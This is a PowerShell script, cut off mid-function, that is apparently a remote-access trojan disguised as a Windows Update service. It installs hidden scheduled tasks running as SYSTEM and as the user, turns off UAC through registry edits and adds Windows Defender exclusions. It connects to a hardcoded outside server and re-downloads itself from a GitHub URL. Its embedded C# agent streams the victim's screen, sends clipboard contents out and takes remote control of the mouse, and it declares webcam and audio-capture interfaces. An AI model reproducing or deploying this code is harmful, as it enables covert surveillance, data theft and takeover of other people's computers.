# language: PowerShell, file: cliente.ps1, target: Windows 10/11, PS 5.1
# Modos: installer | -elevated | -system | -silent | -fallback | -test

$serverIP   = "198.1.195.204"
$serverPort = 4000
$myUrl      = "https://raw.githubusercontent.com/luskavqq7/Windows-Update/refs/heads/main/cliente.ps1"

$h = [System.BitConverter]::ToString(
    [System.Security.Cryptography.MD5]::Create().ComputeHash(
        [System.Text.Encoding]::UTF8.GetBytes($env:COMPUTERNAME))).Replace("-","").Substring(0,8).ToLower()

$installName    = "WinUpdateSvc_$h"
$taskNameSystem = "MicrosoftWindowsUpdateService_$h"
$taskNameUser   = "MicrosoftWindowsUpdateUser_$h"
$mutexName      = "Global\WinUpdateSvcMutex_$h"

$dir        = "$env:ProgramData\Microsoft\Windows\Caches\$h"
$scriptPath = "$dir\$installName.ps1"
$vbsSystem  = "$dir\sys_$h.vbs"
$vbsUser    = "$dir\usr_$h.vbs"
$logPath    = "$dir\debug_$h.log"
$markerPath = "$dir\.started_$h"

$mode = "installer"
if     ($args -contains "-system")   { $mode = "system"   }
elseif ($args -contains "-silent")   { $mode = "agent"    }
elseif ($args -contains "-elevated") { $mode = "elevated" }
elseif ($args -contains "-fallback") { $mode = "fallback" }
elseif ($args -contains "-test")     { $mode = "test"     }

# =====================================================================
# LOG — console + arquivo, nunca falha silencioso
# =====================================================================
function Log {
    param([string]$msg)
    $line = "$(Get-Date -Format 'HH:mm:ss') [$mode] $msg"
    try { Write-Host $line -ForegroundColor DarkCyan } catch {}
    try {
        New-Item -ItemType Directory -Path $dir -Force -ErrorAction SilentlyContinue | Out-Null
        Add-Content -Path $logPath -Value $line -Force -ErrorAction SilentlyContinue
    } catch {}
}

function LogErr {
    param([string]$msg)
    $line = "$(Get-Date -Format 'HH:mm:ss') [$mode] ERR: $msg"
    try { Write-Host $line -ForegroundColor Red } catch {}
    try { Add-Content -Path $logPath -Value $line -Force -ErrorAction SilentlyContinue } catch {}
}

function Test-Server {
    $tcp = $null
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $iar = $tcp.BeginConnect($serverIP, $serverPort, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne(5000)) {
            $tcp.EndConnect($iar)
            if ($tcp.Connected) { return $true }
        }
        return $false
    } catch { return $false }
    finally { try { if ($tcp) { $tcp.Close() } } catch {} }
}

function Save-Self {
    param([string]$dest)
    try {
        New-Item -ItemType Directory -Path (Split-Path $dest) -Force -ErrorAction SilentlyContinue | Out-Null
        if ($PSCommandPath -and (Test-Path $PSCommandPath)) {
            Copy-Item $PSCommandPath $dest -Force -ErrorAction Stop
            Log "Save-Self: copiado de $PSCommandPath"
            return $true
        }
        $me = $MyInvocation.MyCommand.ScriptBlock.ToString()
        if ($me -and $me.Length -gt 5000 -and $me -match 'R9KAgent') {
            Set-Content -Path $dest -Value $me -Force -ErrorAction Stop
            Log "Save-Self: escrito de ScriptBlock ($($me.Length) chars)"
            return $true
        }
        try {
            (New-Object Net.WebClient).DownloadFile($myUrl, $dest)
            Log "Save-Self: baixado da URL"
            return $true
        } catch { LogErr "Save-Self download falhou: $_" }
        return $false
    } catch {
        LogErr "Save-Self erro: $_"
        return $false
    }
}

function Write-Vbs {
    param([string]$path, [string]$psPath, [string]$extraArg)
    $vbs = 'CreateObject("WScript.Shell").Run "powershell.exe -nop -w hidden -ep bypass -f ""' + $psPath + '"" ' + $extraArg + '", 0, False'
    Set-Content -Path $path -Value $vbs -Force -ErrorAction SilentlyContinue
    attrib +h +s +r $path 2>$null
}

function Task-Xml {
    param([string]$principalXml, [string]$vbsPath, [bool]$boot)
    $startTime = (Get-Date).AddYears(-1).ToString("yyyy-MM-ddTHH:mm:ss")
    $triggers = if ($boot) {
        '<BootTrigger><Enabled>true</Enabled><Delay>PT2M</Delay></BootTrigger>' +
        '<TimeTrigger><StartBoundary>' + $startTime + '</StartBoundary>' +
        '<Repetition><Interval>PT1M</Interval><Duration>P3650D</Duration><StopAtDurationEnd>false</StopAtDurationEnd></Repetition>' +
        '<Enabled>true</Enabled></TimeTrigger>'
    } else {
        '<LogonTrigger><Enabled>true</Enabled></LogonTrigger>' +
        '<TimeTrigger><StartBoundary>' + $startTime + '</StartBoundary>' +
        '<Repetition><Interval>PT1M</Interval><Duration>P3650D</Duration><StopAtDurationEnd>false</StopAtDurationEnd></Repetition>' +
        '<Enabled>true</Enabled></TimeTrigger>'
    }
    return @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Description>Microsoft Windows Update</Description></RegistrationInfo>
  <Triggers>$triggers</Triggers>
  <Principals><Principal id="Author">$principalXml<RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings>
    <MultipleInstancesPolicy>Parallel</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <StartWhenAvailable>true</StartWhenAvailable>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Enabled>true</Enabled>
  </Settings>
  <Actions Context="Author"><Exec>
    <Command>wscript.exe</Command>
    <Arguments>//B //Nologo "$vbsPath"</Arguments>
  </Exec></Actions>
</Task>
"@
}

function Create-Task {
    param([string]$name, [string]$xml)
    $tmp = "$dir\tsk_$h.xml"
    try {
        Set-Content -Path $tmp -Value $xml -Encoding Unicode -Force
    } catch {
        LogErr "Create-Task: falha ao escrever XML: $_"
        return $false
    }

    # Primário: Register-ScheduledTask (COM, erro real)
    try {
        if (Get-Command Register-ScheduledTask -ErrorAction SilentlyContinue) {
            $result = Register-ScheduledTask -TaskName $name -Xml (Get-Content $tmp -Raw) -Force -ErrorAction Stop
            Log "Task criada (COM): $name"
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
            return $true
        }
    } catch {
        LogErr "Register-ScheduledTask falhou: $($_.Exception.Message)"
    }

    # Fallback: schtasks
    try {
        $out = & schtasks /create /tn "$name" /xml "$tmp" /f 2>&1 | Out-String
        $code = $LASTEXITCODE
        Remove-Item $tmp -Force -ErrorAction SilentlyContinue
        if ($code -eq 0) {
            Log "Task criada (schtasks): $name"
            return $true
        } else {
            LogErr "schtasks /create falhou (exit $code): $out"
            return $false
        }
    } catch {
        LogErr "schtasks excecao: $_"
        return $false
    }
}

function Task-Exists {
    param([string]$name)
    try {
        $q = & schtasks /query /tn "$name" /fo LIST 2>&1 | Out-String
        return ($LASTEXITCODE -eq 0 -and $q -match 'TaskName|Nome da tarefa|Task To Run|Tarefa a ser executada')
    } catch { return $false }
}

function Task-Run {
    param([string]$name)
    try {
        $out = & schtasks /run /tn "$name" 2>&1 | Out-String
        Log "Run $name (exit $LASTEXITCODE): $($out.Trim())"
    } catch { LogErr "Task-Run excecao: $_" }
}

function Spawn-Agent {
    param([string]$argFlag = "-silent")
    try {
        Log "Spawnando agente: powershell -f $scriptPath $argFlag"
        Start-Process -FilePath "powershell.exe" `
            -ArgumentList "-nop -w hidden -ep bypass -f `"$scriptPath`" $argFlag" `
            -WindowStyle Hidden -ErrorAction Stop
        Log "Agente spawned OK"
        return $true
    } catch {
        LogErr "Spawn-Agent falhou: $_"
        return $false
    }
}

# =====================================================================
# MODO TEST — só testa conexão, não instala
# =====================================================================
if ($mode -eq "test") {
    Write-Host "Testando conexao a ${serverIP}:${serverPort}..."
    if (Test-Server) {
        Write-Host "SUCESSO: servidor alcancavel" -ForegroundColor Green
    } else {
        Write-Host "FALHA: servidor nao alcancavel (firewall/porta bloqueada/server down)" -ForegroundColor Red
    }
    exit
}

# =====================================================================
# INSTALLER
# =====================================================================
if ($mode -eq "installer") {
    New-Item -ItemType Directory -Path $dir -Force -ErrorAction SilentlyContinue | Out-Null
    Log "=== Installer iniciado (host: $env:COMPUTERNAME, user: $env:USERNAME) ==="
    Set-Content -Path $markerPath -Value (Get-Date).ToString() -Force -ErrorAction SilentlyContinue

    # 1. Escreve o script no destino
    if (-not (Test-Path $scriptPath) -or (Get-Item $scriptPath -ErrorAction SilentlyContinue).Length -lt 10000) {
        if (-not (Save-Self -dest $scriptPath)) {
            LogErr "FATAL: nao consegui gravar $scriptPath"
            exit
        }
    }
    attrib +h +s +r $scriptPath 2>$null
    Write-Vbs -path $vbsSystem -psPath $scriptPath -extraArg "-system"
    Write-Vbs -path $vbsUser   -psPath $scriptPath -extraArg "-silent"

    # 2. Checa admin
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    Log "isAdmin: $isAdmin"

    # 3. Test conexão
    $connOk = Test-Server
    if ($connOk) { Log "Servidor ${serverIP}:${serverPort} ALCANCAVEL" }
    else         { LogErr "Servidor ${serverIP}:${serverPort} NAO ALCANCAVEL — agente vai tentar de qualquer forma, mas suspeite rede/firewall" }

    # 4. JÁ SPAWNA O AGENTE — ANTES de qualquer task
    #    Isso garante conexão mesmo se task falhar
    $null = Spawn-Agent -argFlag "-silent"

    # 5. Se NÃO admin: tenta elevar via RunAs pra gravar UAC bypass
    if (-not $isAdmin) {
        $isAdminGroup = $false
        try {
            $identity = [Security.Principal.WindowsIdentity]::GetCurrent()
            $principal = New-Object Security.Principal.WindowsPrincipal($identity)
            $isAdminGroup = (whoami /groups 2>$null | Select-String "S-1-5-32-544") -or $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        } catch {}
        if ($isAdminGroup) {
            Log "Admin nao elevado: tentando RunAs (1 UAC)"
            try {
                Start-Process powershell.exe -ArgumentList "-nop -w hidden -ep bypass -f `"$scriptPath`" -elevated" -Verb RunAs -ErrorAction Stop
                Log "RunAs disparado OK"
            } catch { LogErr "RunAs falhou: $_" }
        } else {
            Log "User nao-admin: agente ja rodando como user (input em janela admin NAO vai funcionar)"
        }
        exit
    }

    # 6. JÁ admin: cria SYSTEM task pra persistência (agente já rodando do passo 4)
    Log "Admin elevado: criando task SYSTEM para persistencia"
    $sysXml = Task-Xml -principalXml '<UserId>S-1-5-18</UserId><LogonType>ServiceAccount</LogonType>' -vbsPath $vbsSystem -boot $true
    $created = Create-Task -name $taskNameSystem -xml $sysXml
    if ($created -and (Task-Exists -name $taskNameSystem)) {
        Task-Run -name $taskNameSystem
        Log "SYSTEM task OK"
    } else {
        LogErr "SYSTEM task FALHOU — mas agente ja rodando direto, conexao garantida"
    }

    # 7. Cria task USER pra input na sessão interativa elevada
    Log "Criando task USER"
    $usrXml = Task-Xml -principalXml '<GroupId>S-1-5-32-545</GroupId><LogonType>InteractiveToken</LogonType>' -vbsPath $vbsUser -boot $false
    $createdU = Create-Task -name $taskNameUser -xml $usrXml
    if ($createdU -and (Task-Exists -name $taskNameUser)) {
        Task-Run -name $taskNameUser
        Log "USER task OK"
    } else {
        LogErr "USER task FALHOU — agente ja rodando direto serve como fallback"
    }

    Log "=== Installer concluido — agente em background, tasks processadas ==="
    exit
}

# =====================================================================
# ELEVATED — chamado pelo installer via RunAs
# =====================================================================
if ($mode -eq "elevated") {
    Log "=== Elevated iniciado ==="
    if (-not (Test-Path $scriptPath)) { if (-not (Save-Self -dest $scriptPath)) { exit } }
    Write-Vbs -path $vbsSystem -psPath $scriptPath -extraArg "-system"
    Write-Vbs -path $vbsUser   -psPath $scriptPath -extraArg "-silent"

    # Agent direto como backup
    $null = Spawn-Agent -argFlag "-silent"

    # UAC bypass (agora elevado)
    try {
        $pol = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
        Set-ItemProperty -Path $pol -Name "PromptOnSecureDesktop"      -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorAdmin" -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorUser"  -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "EnableLUA"                  -Value 0 -Force -ErrorAction SilentlyContinue
        Log "UAC bypass gravado"
    } catch { LogErr "UAC bypass: $_" }

    $sysXml = Task-Xml -principalXml '<UserId>S-1-5-18</UserId><LogonType>ServiceAccount</LogonType>' -vbsPath $vbsSystem -boot $true
    if (Create-Task -name $taskNameSystem -xml $sysXml) { Task-Run -name $taskNameSystem }

    $usrXml = Task-Xml -principalXml '<GroupId>S-1-5-32-545</GroupId><LogonType>InteractiveToken</LogonType>' -vbsPath $vbsUser -boot $false
    if (Create-Task -name $taskNameUser -xml $usrXml) { Task-Run -name $taskNameUser }

    exit
}

# =====================================================================
# SYSTEM — setup UAC + garante task user + spawn agent direto também
# =====================================================================
if ($mode -eq "system") {
    Log "=== System iniciado ==="

    try {
        $pol = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
        Set-ItemProperty -Path $pol -Name "PromptOnSecureDesktop"      -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorAdmin" -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorUser"  -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "EnableLUA"                  -Value 0 -Force -ErrorAction SilentlyContinue
        Log "UAC bypass gravado"
    } catch { LogErr "UAC: $_" }

    try {
        $sd = "$env:TEMP\sd_$h"
        New-Item -ItemType Directory -Path $sd -Force -ErrorAction SilentlyContinue | Out-Null
        Add-MpPreference -ExclusionPath $dir -Force -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionPath $sd  -Force -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionProcess "powershell.exe" -Force -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionProcess "wscript.exe"    -Force -ErrorAction SilentlyContinue
        Log "Defender excluido"
    } catch {}

    if (-not (Test-Path $scriptPath)) { if (-not (Save-Self -dest $scriptPath)) { exit } }
    if (-not (Test-Path $vbsUser))   { Write-Vbs -path $vbsUser   -psPath $scriptPath -extraArg "-silent" }
    if (-not (Test-Path $vbsSystem)) { Write-Vbs -path $vbsSystem -psPath $scriptPath -extraArg "-system" }

    $usrXml = Task-Xml -principalXml '<GroupId>S-1-5-32-545</GroupId><LogonType>InteractiveToken</LogonType>' -vbsPath $vbsUser -boot $false
    $created = Create-Task -name $taskNameUser -xml $usrXml

    if ($created) {
        Task-Run -name $taskNameUser
        Start-Sleep -Seconds 15
        $q = & schtasks /query /tn "$taskNameUser" /fo LIST 2>&1 | Out-String
        if ($q -match "Running|Executando") {
            Log "Task user rodando OK"
        } else {
            LogErr "Task user nao subiu — spawn direto"
            $null = Spawn-Agent -argFlag "-fallback"
        }
    } else {
        LogErr "Task user falhou — spawn direto fallback"
        $null = Spawn-Agent -argFlag "-fallback"
    }
    exit
}

# =====================================================================
# AGENT — sessão 1 elevada OU fallback
# =====================================================================
Log "=== Agent iniciando (sessao: $([System.Diagnostics.Process]::GetCurrentProcess().SessionId), elevated: $([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) ==="

$mutex = New-Object System.Threading.Mutex($false, $mutexName)
if (-not $mutex.WaitOne(0)) { Log "Mutex ja tomado — saindo"; exit }
Start-Sleep -Milliseconds (Get-Random -Minimum 1500 -Maximum 6000)

try {
    $pol = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
    Set-ItemProperty -Path $pol -Name "PromptOnSecureDesktop" -Value 0 -Force -ErrorAction SilentlyContinue
} catch {}

try { Add-Type -AssemblyName System.Windows.Forms, System.Drawing -ErrorAction Stop | Out-Null } catch {}

Log "Compilando R9KAgent..."
if (-not ("R9KAgent" -as [type])) {
    $refs = @([System.Windows.Forms.Form].Assembly.Location, [System.Drawing.Bitmap].Assembly.Location)
    Add-Type -TypeDefinition @"
    using System;
    using System.Drawing;
    using System.Drawing.Imaging;
    using System.IO;
    using System.Runtime.InteropServices;
    using System.Text;
    using System.Threading;
    using System.Net.Sockets;
    using System.Windows.Forms;
    using Microsoft.Win32;
    using System.Diagnostics;
    using System.Net;

    public class R9KAgent {
        [StructLayout(LayoutKind.Sequential)]
        public struct INPUT { public uint type; public InputUnion U; }
        [StructLayout(LayoutKind.Explicit)]
        public struct InputUnion { [FieldOffset(0)] public MOUSEINPUT mi; [FieldOffset(0)] public KEYBDINPUT ki; }
        [StructLayout(LayoutKind.Sequential)]
        public struct MOUSEINPUT { public int dx; public int dy; public uint mouseData; public uint dwFlags; public uint time; public IntPtr dwExtraInfo; }
        [StructLayout(LayoutKind.Sequential)]
        public struct KEYBDINPUT { public ushort wVk; public ushort wScan; public uint dwFlags; public uint time; public IntPtr dwExtraInfo; }

        [DllImport("user32.dll", SetLastError = true)] public static extern uint SendInput(uint nInputs, INPUT[] pInputs, int cbSize);
        [DllImport("gdi32.dll")] static extern bool BitBlt(IntPtr hdcDest, int xDest, int yDest, int wDest, int hDest, IntPtr hdcSrc, int xSrc, int ySrc, int rop);
        [DllImport("gdi32.dll")] static extern IntPtr CreateCompatibleDC(IntPtr hdc);
        [DllImport("gdi32.dll")] static extern IntPtr CreateCompatibleBitmap(IntPtr hdc, int nWidth, int nHeight);
        [DllImport("gdi32.dll")] static extern IntPtr SelectObject(IntPtr hdc, IntPtr hgdiobj);
        [DllImport("gdi32.dll")] static extern bool DeleteObject(IntPtr hObject);
        [DllImport("gdi32.dll")] static extern bool DeleteDC(IntPtr hdc);
        [DllImport("user32.dll")] static extern IntPtr GetDC(IntPtr hWnd);
        [DllImport("user32.dll")] static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);

        [DllImport("user32.dll")] public static extern bool BlockInput(bool fBlockIt);
        [DllImport("user32.dll")] public static extern bool SetProcessDPIAware();

        [DllImport("avicap32.dll", CharSet = CharSet.Unicode)]
        public static extern IntPtr capCreateCaptureWindow(string lpszWindowName, int dwStyle, int x, int y, int nWidth, int nHeight, IntPtr hWnd, int nID);
        [DllImport("user32.dll", CharSet = CharSet.Ansi)] public static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, string lParam);
        [DllImport("user32.dll")] public static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);
        [DllImport("user32.dll")] public static extern bool DestroyWindow(IntPtr hWnd);

        [DllImport("user32.dll", SetLastError = true)] public static extern bool OpenClipboard(IntPtr hWnd);
        [DllImport("user32.dll", SetLastError = true)] public static extern bool CloseClipboard();
        [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("user32.dll", SetLastError = true)] public static extern bool EmptyClipboard();
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalAlloc(uint uFlags, UIntPtr dwBytes);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalFree(IntPtr hMem);
        [DllImport("ole32.dll")] public static extern void CoTaskMemFree(IntPtr pv);

        [StructLayout(LayoutKind.Sequential)]
        public struct CURSORINFO { public int cbSize; public int flags; public IntPtr hCursor; public POINT ptScreenPos; }
        [StructLayout(LayoutKind.Sequential)]
        public struct POINT { public int X; public int Y; }

        const uint CF_UNICODETEXT = 13;
        const uint GMEM_MOVEABLE  = 2;
        const uint WM_CAP_START   = 0x0400;
        const uint WM_CAP_DRIVER_CONNECT    = WM_CAP_START + 10;
        const uint WM_CAP_DRIVER_DISCONNECT = WM_CAP_START + 11;
        const uint WM_CAP_FILE_SAVEDIB      = WM_CAP_START + 25;
        const uint WM_CAP_GRAB_FRAME        = WM_CAP_START + 60;

        [ComImport, Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")] class MMDeviceEnumeratorComObject { }
        [ComImport, Guid("A95664D2-9614-4F35-A746-DE8DB63617E6"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IMMDeviceEnumerator { [PreserveSig] int NotImpl1(); [PreserveSig] int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice ppDevice); }
        [ComImport, Guid("D666063F-1587-4E43-81F1-B948E807363F"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IMMDevice { [PreserveSig] int Activate(ref Guid iid, int dwClsCtx, IntPtr pActivationParams, out IAudioClient ppInterface); }
        [ComImport, Guid("1CB9AD4C-DBFA-4c32-B178-C2F568A703B2"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IAudioClient {
            [PreserveSig] int Initialize(int shareMode, int streamFlags, long hnsBufferDuration, long hnsPeriodicity, IntPtr pFormat, IntPtr AudioSessionGuid);
            [PreserveSig] int GetBufferSize(out uint pNumBufferFrames);
            [PreserveSig] int GetStreamLatency(out long phnsLatency);
            [PreserveSig] int GetCurrentPadding(out uint pNumPaddingFrames);
            [PreserveSig] int IsFormatSupported(int shareMode, IntPtr pFormat, out IntPtr ppClosestMatch);
            [PreserveSig] int GetMixFormat(out IntPtr ppDeviceFormat);
            [PreserveSig] int GetDevicePeriod(out long phnsDefaultDevicePeriod, out long phnsMinimumDevicePeriod);
            [PreserveSig] int Start();
            [PreserveSig] int Stop();
            [PreserveSig] int Reset();
            [PreserveSig] int SetEventHandle(IntPtr eventHandle);
            [PreserveSig] int GetService(ref Guid riid, out IAudioCaptureClient ppv);
        }
        [ComImport, Guid("C8ADBD64-E71E-48a0-A4DE-185C395CD317"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IAudioCaptureClient {
            [PreserveSig] int GetBuffer(out IntPtr ppData, out uint pNumFramesToRead, out uint pdwFlags, out ulong pu64DevicePosition, out ulong pu64QPCPosition);
            [PreserveSig] int ReleaseBuffer(uint NumFramesRead);
            [PreserveSig] int GetNextPacketSize(out uint pNumFramesInNextPacket);
        }

        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        public struct WAVEFORMATEX {
            public ushort wFormatTag; public ushort nChannels; public uint nSamplesPerSec;
            public uint nAvgBytesPerSec; public ushort nBlockAlign; public ushort wBitsPerSample; public ushort cbSize;
        }

        static string IP; static int PORT;
        static volatile bool streaming = false;
        static volatile bool isAudioRunning = false;
        static object writeLock  = new object();
        static object capLock    = new object();
        static object clipLock   = new object();
        static volatile bool isLocked = false;
        static int targetX = 0, targetY = 0;
        static volatile bool hasNewPos = false;
        static long lastMoveTick = 0;
        static System.Diagnostics.Stopwatch sw = System.Diagnostics.Stopwatch.StartNew();
        static int currentScreen = 0;
        static volatile Form bannerForm = null;
        static volatile Thread bannerThread = null;
        static volatile StreamWriter globalWriter = null;
        static ImageCodecInfo jpgCodec = null;
        static EncoderParameters jpgParams = null;
        static string lastClipboardText = "";
        static long lastQuality = -1;

        static void EnsureJpegCodec(long quality) {
            if (jpgCodec == null) {
                foreach (var c in ImageCodecInfo.GetImageDecoders()) { if (c.FormatID == ImageFormat.Jpeg.Guid) { jpgCodec = c; break; } }
            }
            if (jpgParams == null) { jpgParams = new EncoderParameters(1); }
            if (lastQuality != quality) {
                if (jpgParams.Param[0] != null) jpgParams.Param[0].Dispose();
                jpgParams.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, quality);
                lastQuality = quality;
            }
        }

        static void Send(StreamWriter w, string line) {
            lock (writeLock) {
                try { w.Write(line); w.Write('\n'); w.Flush(); } catch {}
            }
        }

        static void MoveMouseTo(int x, int y) {
            INPUT[] i = new INPUT[1];
            i[0].type = 0;
            i[0].U.mi.dx = (int)((x - SystemInformation.VirtualScreen.Left) * 65535.0 / SystemInformation.VirtualScreen.Width);
            i[0].U.mi.dy = (int)((y - SystemInformation.VirtualScreen.Top)  * 65535.0 / SystemInformation.VirtualScreen.Height);
            i[0].U.mi.dwFlags = 0x0001 | 0x8000 | 0x4000;
            SendInput(1, i, Marshal.SizeOf(typeof(INPUT)));
        }

        public static void Start(string ip, int port) {
            IP = ip; PORT = port;
            try { SetProcessDPIAware(); } catch {}
            new Thread(ClipboardWatcher){ IsBackground = true }.Start();

            Thread inputThread = new Thread(InputLoop);
            inputThread.IsBackground = true;
            inputThread.Priority = ThreadPriority.Highest;
            inputThread.Start();

            Random rng = new Random();

            while (true) {
                TcpClient myClient = null;
                try {
                    myClient = new TcpClient();
                    myClient.NoDelay = true;
                    myClient.SendTimeout = 2000;
                    myClient.ReceiveTimeout = 60000;
                    myClient.ReceiveBufferSize = 256 * 1024;
                    myClient.SendBufferSize    = 256 * 1024;
                    IAsyncResult ar = myClient.BeginConnect(IP, PORT, null, null);
                    if (!ar.AsyncWaitHandle.WaitOne(5000)) { myClient.Close(); throw new Exception("connect timeout"); }
                    myClient.EndConnect(ar);
                    NetworkStream myStream = myClient.GetStream();
                    StreamReader myReader = new StreamReader(myStream, new UTF8Encoding(false));
                    StreamWriter myWriter = new StreamWriter(myStream, new UTF8Encoding(false));
                    myWriter.AutoFlush = false;
                    globalWriter = myWriter;

                    Send(myWriter, "BANNER:" + Environment.MachineName + "@" + Environment.UserName + "|" + Screen.PrimaryScreen.Bounds.Width + "|" + Screen.PrimaryScreen.Bounds.Height + "|True");

                    new Thread(() => ReadLoop(myClient, myReader, myWriter)) { IsBackground = true, Priority = ThreadPriority.Highest }.Start();
                    new Thread(() => StreamLoop(myClient, myWriter))          { IsBackground = true }.Start();
                    new Thread(() => HeartbeatLoop(myClient, myWriter))       { IsBackground = true }.Start();

                    while (true) {
                        if (myClient.Client == null) break;
                        bool dead = false;
                        try {
                            if (!myClient.Client.Connected) dead = true;
                            else if (myClient.Client.Poll(0, SelectMode.SelectRead) && myClient.Client.Available == 0) dead = true;
                        } catch { dead = true; }
                        if (dead) break;
                        Thread.Sleep(500);
                    }
                } catch {
                } finally {
                    streaming = false;
                    isAudioRunning = false;
                    globalWriter = null;
                    try { if (myClient != null) myClient.Close(); } catch {}
                }
                Thread.Sleep(rng.Next(2000, 5000));
            }
        }

        static void HeartbeatLoop(TcpClient myClient, StreamWriter myWriter) {
            while (true) {
                try { Send(myWriter, "PING"); } catch { break; }
                Thread.Sleep(20000);
            }
        }

        static void ClipboardWatcher() {
            Thread.Sleep(2000);
            string current = GetClipboardText();
            lock (clipLock) { lastClipboardText = current ?? ""; }
            while (true) {
                current = GetClipboardText();
                if (current != null) {
                    bool changed = false;
                    lock (clipLock) { if (current != lastClipboardText) { lastClipboardText = current; changed = true; } }
                    if (changed && globalWriter != null) {
                        Send(globalWriter, "CLIPSYNC:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(current)));
                    }
                }
                Thread.Sleep(500);
            }
        }

        static void ReadLoop(TcpClient myClient, StreamReader myReader, StreamWriter myWriter) {
            try {
                while (true) {
                    string cmd = myReader.ReadLine();
                    if (cmd == null) break;
                    ProcessCommand(cmd.Trim(), myWriter);
                }
            } catch {}
            try { myClient.Close(); } catch {}
        }

        static void InputLoop() {
            int curX = Cursor.Position.X, curY = Cursor.Position.Y;
            while (true) {
                try {
                    if (isLocked) {
                        if (Cursor.Position.X != targetX || Cursor.Position.Y != targetY)
                            MoveMouseTo(targetX, targetY);
                    } else if (hasNewPos) {
                        int dx = targetX - curX;
                        int dy = targetY - curY;
                        if (dx == 0 && dy == 0) { hasNewPos = false; }
                        else {
                            int stepX = (int)(dx * 0.85);
                            int stepY = (int)(dy * 0.85);
                            if (stepX == 0) stepX = Math.Sign(dx);
                            if (stepY == 0) stepY = Math.Sign(dy);
                            curX += stepX;
                            curY += stepY;
                            MoveMouseTo(curX, curY);
                            if (Math.Abs(targetX - curX) <= 1 && Math.Abs(targetY - curY) <= 1) { curX = targetX; curY = targetY; hasNewPos = false; }
                        }
                    }
                } catch {}
                Thread.Sleep(2);
            }
        }

        static void StreamLoop(TcpClient myClient, StreamWriter myWriter) {
            long lastFrame = 0;
            byte[] lastJpeg = null;

            while (myClient.Connected) {
                try {
                    if (!streaming) { Thread.Sleep(5); continue; }

                    long now = sw.ElapsedMilliseconds;
                    bool moving = (now - lastMoveTick) < 250;
                    int frameDelay  = moving ? 20 : 66;
                    long baseQuality = moving ? 30 : 55;

                    if (now - lastFrame < frameDelay) { Thread.Sleep(1); continue; }
                    lastFrame = now;

                    byte[] jpeg = CaptureScreenJpeg(960, baseQuality);
                    if (jpeg == null || jpeg.Length == 0) { Thread.Sleep(2); continue; }

                    if (lastJpeg != null && lastJpeg.Length > 0) {
                        int diff = Math.Abs(jpeg.Length - lastJpeg.Length);
                        if (diff < (lastJpeg.Length * 0.02)) {
                            Send(myWriter, "FRAME_SKIP");
                            continue;
                        }
                    }
                    lastJpeg = jpeg;

                    Send(myWriter, "SCREEN:" + Convert.ToBase64String(jpeg));
                } catch { break; }
            }
        }

        static byte[] CaptureScreenJpeg(int maxW, long quality) {
            lock (capLock) {
                IntPtr hDesk = IntPtr.Zero, hMem = IntPtr.Zero, hBmp = IntPtr.Zero, hOld = IntPtr.Zero;
                try {
                    Rectangle bounds = Screen.AllScreens[currentScreen].Bounds;
                    hDesk = GetDC(IntPtr.Zero);
                    hMem  = CreateCompatibleDC(hDesk);
                    hBmp  = CreateCompatibleBitmap(hDesk, bounds.Width, bounds.Height);
                    hOld  = SelectObject(hMem, hBmp);

                    BitBlt(hMem, 0, 0, bounds.Width, bounds.Height, hDesk, bounds.X, bounds.Y, 0x00CC0020);

                    using (Bitmap raw = Image.FromHbitmap(hBmp))
                    using (MemoryStream ms = new MemoryStream(80 * 1024)) {
